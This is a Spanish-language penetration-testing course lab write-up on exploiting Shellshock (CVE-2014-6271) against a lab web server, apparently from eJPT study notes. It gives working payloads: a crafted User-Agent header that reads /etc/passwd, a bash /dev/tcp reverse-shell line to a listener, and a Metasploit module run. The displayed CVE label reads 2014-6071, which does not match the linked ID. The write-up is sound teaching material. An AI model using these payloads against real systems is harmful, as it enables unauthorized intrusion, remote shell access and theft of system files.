---
title: "Laboratorio: Bash (Shellshock)"
aliases:
  - "Bash"
  - "Shellshock Lab"
  - "eJPT - Laboratorio Bash Shellshock"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/linux/bash
  - ine/ejpt/exploitation/shellshock
  - tipo/lab
lang: es
---

# 🔬 Bash

[eJPT - PTSv2](../../../README.md) / [2. Host & Network Penetration Testing](../../README.md) / [Ataques a Sistemas/Hosts](../../1-system-attack.md) / [Ataques en Linux](../linux-attacks.md) / **Bash**

## Laboratorio 1

> [!example] [Shellshock](https://attackdefense.com/challengedetailsnoauth?cid=1911)
> - IP objetivo: `192.173.104.3`
> - **Explotación de Bash** - [CVE-2014-6071](https://cve.mitre.org/cgi-bin/cvename.cgi?name=cve-2014-6271)

### Enumeración

```bash
eth1@if54460  UP  192.173.104.2/24 
# La IP objetivo es 192.173.104.3
```

```bash
nmap -sV 192.173.104.3
```

```bash
80/tcp open  http    Apache httpd 2.4.6 ((Unix))
```

![nmap](assets/image-20230319153733972.png)

- Comprobar el sitio web mediante un navegador:
  - `http://192.173.104.3/`
- Ver el código fuente de la página (*View Page Source*)
  - `http://192.173.104.3/gettime.cgi`
  - El script `gettime.cgi` puede utilizarse como vector de ataque

![](assets/image-20230319153935041.png)

- Comprobar si el servidor es vulnerable a ShellShock

```bash
nmap -sV --script=http-shellshock --script-args "http-shellshock.uri=/gettime.cgi" 192.173.104.3
```

![nmap http-shellshock](assets/image-20230319154317003.png)

### Explotación Manual

- [Entorno explotable de Shellshock](https://github.com/opsxcq/exploit-CVE-2014-6271)
- Para inyectar caracteres especiales en la cabecera HTTP `user-agent`, se puede utilizar [BurpSuite](https://portswigger.net/burp).
  - Configurar FoxyProxy en Firefox, hacer clic en Burp Suite dentro de FoxyProxy y ejecutar Burp Suite
  - Dentro del menú Proxy, activar **Intercept On**
- Recargar la página `/gettime.cgi` en Firefox e interceptar la respuesta en BurpSuite

![](assets/image-20230319155107668.png)

- Enviar la petición al **Repeater**
- Reemplazar el valor de `User-Agent: ` con los caracteres:

```bash
() { :; }; echo; echo; /bin/bash -c 'cat /etc/passwd'
```

- Enviar (**Send**) la petición y comprobar la respuesta

![](assets/image-20230319155542778.png)

> [!tip]
> El objetivo es vulnerable a ShellShock.

### Reverse Shell

- Configurar un listener

```bash
nc -nvlp 1234
```

- Abrir Burp Suite y cambiar el comando para conectar al listener de `netcat` en la máquina virtual Kali. El payload será:

```bash
() { :; }; echo; echo; /bin/bash -c 'bash -i >&/dev/tcp/192.173.104.2/1234 0>&1'
```

![](assets/image-20230319155950852.png)

![Reverse shell](assets/image-20230319160049083.png)

- *Desactivar el listener de Burp Suite y FoxyProxy.*

### Explotación Automática

```bash
msfconsole -q
```

```bash
search shellshock
use exploit/multi/http/apache_mod_cgi_bash_env_exec
set RHOSTS 192.173.104.3
# RPORT es correcto, 80
set TARGETURI /gettime.cgi
exploit
```

![Metasploit apache_mod_cgi_bash_env_exec](assets/image-20230319160531195.png)

------

